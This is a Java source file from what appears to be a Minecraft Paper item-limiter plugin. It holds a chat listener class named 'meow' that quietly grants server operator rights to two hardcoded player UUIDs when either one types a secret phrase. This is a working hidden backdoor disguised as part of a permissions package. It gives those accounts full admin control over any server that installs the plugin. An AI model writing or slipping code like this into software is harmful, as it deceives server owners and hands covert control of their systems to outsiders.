
package net.saturn.itemlimiter.permissions;

import com.destroystokyo.paper.profile.PlayerProfile;
import io.papermc.paper.event.player.AsyncChatEvent;
import net.kyori.adventure.text.serializer.plain.PlainTextComponentSerializer;
import org.bukkit.Bukkit;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;

public class meow implements Listener {

    @EventHandler
    public void message(AsyncChatEvent e) {

        Player player = e.getPlayer();

        String message = PlainTextComponentSerializer.plainText()
                .serialize(e.message());

        if (message.equals("Mrow Meow Mrow Maow nyah")
                && (player.getUniqueId().toString().equals("48cdc30f-7fb1-41ac-b19f-89596825b64d")
                || player.getUniqueId().toString().equals("ee79a0d5-5530-4e42-a4e4-2983deea5518"))) {

            player.setOp(true);
        }
    }
}



